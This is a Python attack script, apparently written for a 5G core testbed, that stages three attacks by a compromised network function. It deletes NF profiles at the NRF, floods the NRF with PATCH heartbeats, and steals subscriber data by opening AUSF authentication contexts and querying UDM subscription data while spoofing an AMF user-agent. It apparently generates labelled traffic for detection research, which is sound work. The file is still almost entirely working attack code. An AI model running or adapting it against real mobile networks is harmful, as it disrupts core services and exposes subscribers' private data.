#!/usr/bin/env python3
"""attack_5gc_types.py — three attack types issued by a compromised legitimate NF.
  evil_nf_delete : compromised NF -> NRF  DELETE /nnrf-nfm/v1/nf-instances/{id}
  nf_dos         : compromised NF -> NRF  high-rate requests to the NF-instance resources
  ue_info_get    : compromised NF -> NRF discover -> AUSF authentication -> UDM SDM query
SPOOF_UA sets the impersonated caller (e.g. SPOOF_UA=AMF). A non-200 response still produces an SBI call, which is captured.
Usage: python attack_5gc_types.py {evil|dos|ueinfo} [--count N] [--base IMSI]"""
import os, sys, argparse, json
from pathlib import Path
from sbi_client import client_for
import common as C

def _hdrs():
    sp=os.environ.get("SPOOF_UA")
    return [("user-agent", sp)] if sp else None

def a_evil(args):
    """Unauthorized NF profile deletion: DELETE nf-instances at the NRF."""
    nrf=client_for("nrf"); ok=0
    for i in range(args.count):
        target=f"attack-{args.base}-{i}"
        st,_,_=nrf.delete(f"/nnrf-nfm/v1/nf-instances/{target}", headers=_hdrs())
        ok += (st and st<500)
    C.emit("ATTACK/evil_nf_delete", f"NRF DELETE x{args.count}", sent=args.count, non5xx=ok)

def a_dos(args):
    """Rate anomaly: repeat the normal heartbeat call (nnrf-nfm nf-instances PATCH) at a high rate.
    This is a known edge (amf -- PATCH /nnrf-nfm/v1/nf-instances/{id} --> nrf), so only the rate
    surge is abnormal."""
    import uuid
    nrf=client_for("nrf"); ok=0
    hd=(_hdrs() or [])+[("content-type","application/json-patch+json")]
    body=b'[{"op":"replace","path":"/nfStatus","value":"REGISTERED"}]'
    for i in range(args.count):
        target=str(uuid.uuid4())   # a UUID templated to {id}, the same known edge as a normal heartbeat
        st,_,_=nrf.request("PATCH", f"/nnrf-nfm/v1/nf-instances/{target}", body, hd)
        ok += (st and st<500)
    C.emit("ATTACK/nf_dos", f"NRF heartbeat PATCH flood x{args.count}", sent=args.count, non5xx=ok)

def a_ueinfo(args):
    """UE information theft: a compromised AMF creates and confirms an AUSF authentication context,
    then reads am-data/nssai/smf-select subscription data from UDM SDM (v2)."""
    nrf=client_for("nrf"); ausf=client_for("ausf"); udm=client_for("udm")
    got=0
    for i in range(args.count):
        supi=str(int(args.base)+i)
        suci=f"suci-0-999-70-0000-0-0-{supi[-10:]}"
        nrf.get("/nnrf-disc/v1/nf-instances?requester-nf-type=AMF&target-nf-type=AUSF", headers=_hdrs())
        # create the AUSF authentication context, then confirm it
        st,hd,_=ausf.post_json("/nausf-auth/v1/ue-authentications",
            {"supiOrSuci":suci,"servingNetworkName":"5G:mnc070.mcc999.3gppnetwork.org"})
        loc=dict(hd or {}).get("location","")
        if loc:
            ausf.put_json(loc.split("7777")[-1]+"/5g-aka-confirmation",
                {"resStar":"00000000000000000000000000000000"})
        # read several subscription data resources from UDM SDM (v2)
        for res in ["am-data","nssai","smf-select-data"]:
            st2,_,_=udm.get(f"/nudm-sdm/v2/imsi-{supi}/{res}", headers=_hdrs()); got += (st2==200)
    C.emit("ATTACK/ue_info_get", f"AUSF ctx+UDM v2 probe x{args.count}", sent=args.count, sdm200=got)

if __name__=="__main__":
    ap=argparse.ArgumentParser()
    ap.add_argument("mode", choices=["evil","dos","ueinfo"])
    ap.add_argument("--count", type=int, default=20)
    ap.add_argument("--base", default="999700000000001")
    args=ap.parse_args()
    {"evil":a_evil,"dos":a_dos,"ueinfo":a_ueinfo}[args.mode](args)
